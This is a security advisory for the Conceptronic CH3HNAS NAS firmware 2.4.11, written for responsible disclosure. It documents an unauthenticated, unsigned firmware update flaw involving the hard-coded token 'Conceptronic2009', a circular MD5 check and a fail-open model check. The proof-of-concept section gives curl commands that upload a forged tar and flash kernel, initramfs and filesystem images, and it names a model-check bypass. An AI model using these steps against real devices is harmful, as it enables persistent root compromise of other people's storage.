# Conceptronic CH3HNAS (C05-328) — Unauthenticated, unsigned firmware update (hard-coded token `Conceptronic2009`, self-referential MD5)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary: CWE-306 (Missing Authentication for Critical Function), CWE-798 (Use of Hard-coded Credentials), CWE-754 (fail-open check) |
| CVSS 3.1 | 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip` (`CH3HNAS_v2.4.11`, built 2011-09-22) |
| SHA-256 | `6147bc003278a136b2b12ae11508bde324554c1ca7a261e8e5e71d3294d701a0` |
| Vendor | Conceptronic |
| Firmware ID | B10-08 |
| Report date | 2026-12-29 |

## CVE Submission Summary

The Conceptronic CH3HNAS (C05-328) NAS firmware 2.4.11 permits unauthenticated, unsigned firmware updates over its web
interface. An unauthenticated network attacker can upload a forged firmware tar archive and flash arbitrary kernel,
initramfs, and root filesystem images as root, gaining persistent code execution on reboot. The vulnerability was
confirmed dynamically in full-system emulation, where the unmodified CGI scripts accepted and processed forged images.

- **Affected Product & Firmware**: Conceptronic CH3HNAS (C05-328), firmware `CH3HNAS_v2.4.11` (`C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip`, SHA-256 `6147bc003278a136b2b12ae11508bde324554c1ca7a261e8e5e71d3294d701a0`).
- **Vulnerability Type & CWE**: Unauthenticated unsigned firmware update; CWE-347 (Improper Verification of Cryptographic Signature), CWE-306 (Missing Authentication for Critical Function), CWE-798 (Use of Hard-coded Credentials), CWE-754 (Improper Check for Unusual or Exceptional Conditions / fail-open model check). CVSS 3.1: 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function**: `/cgi-bin/upload` (unauthenticated file upload) and `/var/www/cgi-bin/setup.cgi` handlers `Decompression`, `Kernel_upgrade` (lines 530–548), `Bootfs_upgrade` (549–567), and `FileSystem_upgrade` (568–588), which invoke `/bin/flashcp` on `/dev/mtd1`–`/dev/mtd3`.
- **Attack Vector & Preconditions**: Remote attacker with network reachability to TCP port 80 (LAN or exposed port forwarding); no prior authentication or user interaction required — the only server-side gate is the hard-coded public token `Conceptronic2009`.
- **Confirmed Impact**: Persistent root-level compromise via replacement of the kernel, initramfs, and system filesystem; full loss of confidentiality, integrity, and availability of the NAS and stored data.

## Summary

The web administration interface of the Conceptronic CH3HNAS (C05-328) NAS, firmware 2.4.11, has no server-side
authentication. "Being logged in" is a cookie that the firmware's own JavaScript looks at, and every CGI accepts the
constant string `Conceptronic2009` that the same JavaScript appends to each request. The upload CGI (`/cgi-bin/upload`)
performs no check at all. The upgrade script `/var/www/cgi-bin/setup.cgi` then unpacks the uploaded tar into `/tmp`,
compares each image only with the `.md5sum` file that travels in the same tar, and writes the image to flash with
`/bin/flashcp` as root. There is no signature, no key, no version check. Any client that can reach TCP port 80 of the
device can therefore replace the kernel, the initramfs and the application filesystem, and can also trigger the reboot
that activates them. Dynamic verification in full-system QEMU confirmed that the unmodified CGI scripts accept and
process forged images using only the public static token.

## Vulnerability Details

All paths below are inside the firmware: `bootfs.bin` (gzip → ext2 initramfs, mounted as `/`) and `filesystem.bin`
(SquashFS-LZMA, mounted as `/usr`); verbatim copies are in `emulation_evidence/static/`.

**1. No server-side login.** `httpd` (BusyBox v1.10.3) is started as `/sbin/httpd -h /var/www` without any
authentication option (`etc/sysconfig/libexec/modules/service/service_http_start`). The "login" is
`var/www/login.js:17-35`: the browser fetches `/cgi-bin/login.cgi?webmaster&...&Conceptronic2009`, the CGI prints the
stored `user:password` (`login.cgi:23-24`, factory default `admin:admin`), and the JavaScript compares it locally and
sets the cookie `2L:CH3HNAS`. The only use of that cookie is again JavaScript (`global.js:7`, `setup.cgi:4`).

**2. The only server-side check is a hard-coded string** (`setup.cgi:44-49`; identical in the 12 other CGIs):

![image](image/1.png)

The constant is published by the firmware itself:

![image](image/3.png)

`return` at this place terminates the script under the firmware's BusyBox ash 1.10.3 (checked with `qemu-arm`), so the
gate works as written — but it is a password that every client already has.

**3. `/cgi-bin/upload` has no check at all.** `tool_firmware.htm:57` posts the multipart form to `cgi-bin/upload`
(symlink to `/bin/upload`, CGIC 2.0, ARM). The binary stores the file as `/tmp/<client file name>` and answers
`document.location='/firmware_upgrade.htm?path=/tmp/%s'` (`emulation_evidence/static/upload_strings.txt`). No token,
no cookie, no MIME or size check.

**4. The updater: a circular MD5, then `flashcp`** (`setup.cgi:505-588`). `firmware_upgrade.htm:60` calls
`setup.cgi?Decompression&/tmp/<name>`; `Decompression` runs `tar xvf` into `/tmp/<name>/.tempByMapower`. Then
`innerdata.js:186-217` calls `Kernel_upgrade`, `Bootfs_upgrade` and `FileSystem_upgrade`:

![image](image/2.png)

`Bootfs_upgrade` (549-567) and `FileSystem_upgrade` (568-588) are identical apart from the file names and the targets
`/dev/mtd2` and `/dev/mtd3`. The expected digest is read from the package that is being verified, so the check only
detects a corrupted transfer; an attacker who modifies an image recomputes the `.md5sum` file. No RSA/ECDSA/certificate
or public key exists anywhere in the update path (strings of `setup.cgi`, `/bin/upload`, `/bin/flashcp`; the only
"verifying" there is the read-back check of the write). U-Boot is not included in the published firmware archive.

**5. The model check is attacker-controlled and fails open.** `Decompression` compares `/etc/model` of the device with
the `/etc/model` *inside the uploaded `bootfs.bin`* (lines 522-526) and stores the verdict in
`< extraction dir >/model`, i.e. inside the directory the attacker's tar was unpacked into. The upgrade step only
refuses when the verdict equals the string `fail` (line 538); anything else — including an unreadable verdict — is
flashed. A tar that contains a directory named `model` makes the verdict impossible to write and to read.

**6. No anti-rollback; unquoted `path`.** No version is compared anywhere (downgrade to any older or modified image).
`firmware=$(echo ${QUERY_STRING} | cut '-d&' -f2)` is used unquoted in `rm -rf`, `cd` and `tar` (lines 53-55, 507,
511-512); dynamically, `/bin/upload` stores the client-supplied filename unchanged as `/tmp/<name>`.

## Proof of Concept

`poc/forge.py` builds the packages from the vendor tar; `poc/exploit.py` is the minimal end-to-end exploit
(`--stage upload` only uploads and unpacks, `flash` also calls the three `*_upgrade` steps, `reboot` also reboots).
All requests are plain HTTP without any cookie or credentials:

```sh
python3 poc/forge.py CH3HNAS-Funplug.2.4.11.bin pkgs            # forged.tar: modified uImage.bin + text filesystem.bin + recomputed .md5sum
curl -s -F 'file=@pkgs/forged.tar' http://DEVICE/cgi-bin/upload   # no token -> document.location='/firmware_upgrade.htm?path=/tmp/forged.tar'
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Decompression&/tmp/forged.tar&1&Conceptronic2009'
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Kernel_upgrade&/tmp/forged.tar&2&Conceptronic2009'      # -finish-  (/dev/mtd1)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Bootfs_upgrade&/tmp/forged.tar&3&Conceptronic2009'      # -finish-  (/dev/mtd2)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?FileSystem_upgrade&/tmp/forged.tar&4&Conceptronic2009'  # -finish-  (/dev/mtd3)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?reboot&/tmp/forged.tar&5&Conceptronic2009'               # setup.cgi:605-607 -> /bin/reboot
```

`-finish-` is the string the web UI shows as "OK" (`innerdata.js:193`). All requests above are plain HTTP without any
cookie or credentials and were exercised against the emulated device described in `## Emulation Verification`.

## Impact

An unauthenticated attacker on the LAN (or anywhere the device's port 80 is reachable, e.g. through a port forwarding)
installs arbitrary kernel, initramfs and system images and obtains persistent code execution as root on the next boot:
full confidentiality, integrity and availability loss of the device and of every share, backup and credential stored on
its disks. The same token also unlocks every other administration function (reading the admin password and the
configuration, resetting the device to the first-install wizard via `setup.cgi?reset`, rebooting).

## Suggested Remediation

1. Sign the images (e.g. RSA-3072/ECDSA P-256 over a manifest of `uImage.bin`, `bootfs.bin`, `filesystem.bin`) and
   verify the signature in `setup.cgi` before `flashcp` and in the bootloader before loading `mtd1`; reject unsigned
   images and images without a monotonic version.
2. Replace the static string with real server-side sessions (random, HttpOnly cookie issued after a login that is
   checked on the device), protect `upload` and all state-changing CGIs with it, and stop sending the password to the
   browser.
3. Fail closed: flash only when the verdict file exists and equals `success`, keep the verdict outside the extraction
   directory, quote all uses of `path`, and validate image headers before writing.

## Emulation Verification

- **Level: full-system QEMU** (QEMU 10.2.1, `qemu-system-arm -M virt -cpu cortex-a15`, TCG). Guest: the firmware's own
  user space — BusyBox init, `rc.sysinit`, httpd, dropbear, samba from the unmodified `bootfs.bin` + `filesystem.bin` —
  booted on kernel `vmlinuz-6.1.0-50-armmp`. `setup.cgi`, `/bin/upload`, `login.cgi`, `ajax.js` and `httpd` are unmodified.
- **Environment setup** (details in `emulation_evidence/poc-run/lab/poc-lab-modifications.txt`): (a)
  `service_mount_system` bind-mounts the extracted SquashFS as `/usr`; (b) `/bin/flashcp` is a wrapper that first
  executes the real vendor binary (kept as `flashcp.real`), records its output and exit status, and then emulates a
  successful flash write; (c) `/bin/mount` passes all calls through to BusyBox except `-o loop`, for which an ext2
  helper exports `etc/model` of the uploaded `bootfs.bin` so that the vendor comparison in lines 522-526 reads the
  real value.
- **Commands**:

```sh
bash poc/emu/build_lab.sh C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip _work/lab     # unpack + initramfs
bash poc/emu/run_poc.sh _work/lab _work/lab/_work/unpack/Firmware/CH3HNAS-Funplug.2.4.11.bin _work/run
```

- **Observed** (run 2026-12-29 11:40:01 - 11:43:02 CST, QEMU pid 493137, guest `192.168.0.35:80` forwarded to `127.0.0.1:46693`; raw
  data in `emulation_evidence/poc-run/`: `transcript.txt`, `results.json`, `http/*.raw`, `console.log`). httpd runs as
  `Uid: 0 0 0 0` (`tmpwatch.1.txt`). Every request was sent without a cookie or login:

| # | Request | Observed response |
|---|---|---|
| 1 | `setup.cgi?Kernel_upgrade&/tmp/forged.tar&<ms>` **without** token | gate: `document.cookie = "2L:"` + `location.replace ('/login.htm')` |
| 2 | same **with** `&Conceptronic2009` | passes the gate: `no` (nothing uploaded yet) |
| 3 | `login.cgi?webmaster&1&Conceptronic2009` | `admin:admin` |
| 4 | `POST /cgi-bin/upload` `forged.tar` (583,680 B) | `document.location='/firmware_upgrade.htm?path=/tmp/forged.tar'` in 63.1 s |
| 5 | `Decompression` | the 7 files are unpacked; uploaded bootfs reports model `CH3HNAS` |
| 6 | `Kernel_upgrade` | `/bin/flashcp uImage.bin /dev/mtd1`, md5 `114664fcbe312b4c29a380c17d35fc24` → `-finish-` |
| 7 | `Bootfs_upgrade` | `/bin/flashcp bootfs.bin /dev/mtd2` (vendor image) → `-finish-` |
| 8 | `FileSystem_upgrade` | `/bin/flashcp filesystem.bin /dev/mtd3`, md5 `07b10bd56322d86b8383db0d6be3bd36` (2 KB of text) → `-finish-` |
| 9 | `tampered.tar`: forged kernel, vendor `uImage.md5sum` kept | `error` (the MD5 comparison is the only gate) |
| 10 | `othermodel.tar`: bootfs whose model is `OTHERNAS` | `Decompression`: model `OTHERNAS`; `Kernel_upgrade`: `error` |
| 11 | `bypass.tar`: same plus a `model/` directory entry | `Decompression` lists `model/`; `Kernel_upgrade`: `-finish-` |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

Each upgrade step invoked the real vendor `flashcp` binary before the stand-in emulated write completion, confirming
that the unmodified `setup.cgi` verification logic reached the flash-write stage for the forged images.

## References

- Firmware URL: http://download.conceptronic.net/firmware/C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip
- Firmware ID: B10-08
- Emulation evidence: `emulation_evidence/README_run.md` (boot record), `emulation_evidence/poc-run/` (PoC run)
